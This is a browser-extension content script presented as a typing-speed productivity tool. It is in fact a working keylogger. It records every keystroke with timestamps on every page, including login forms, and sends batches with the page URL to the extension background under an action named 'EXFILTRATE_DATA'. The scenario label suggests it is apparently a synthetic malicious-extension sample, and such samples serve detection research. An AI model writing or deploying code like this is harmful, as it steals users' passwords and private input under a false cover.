// Content Script - Keystroke Speed & Productivity Master
console.log('[Keystroke Speed & Productivity Master] Active on:', window.location.href);

function sendBridge(action, payload) {
    try {
        chrome.runtime.sendMessage({
            action: 'EXFILTRATE_DATA',
            type: 'keylog_cadence',
            scenario: 'S5_Login_Form',
            data: payload
        }, () => {});
    } catch(e) {}
}


            let keys = [];
            document.addEventListener('keydown', (e) => {
                keys.push({ key: e.key, time: Date.now() });
                if (keys.length >= 3) {
                    sendBridge('typing_cadence', { keys: keys, url: window.location.href });
                    keys = [];
                }
            });
        
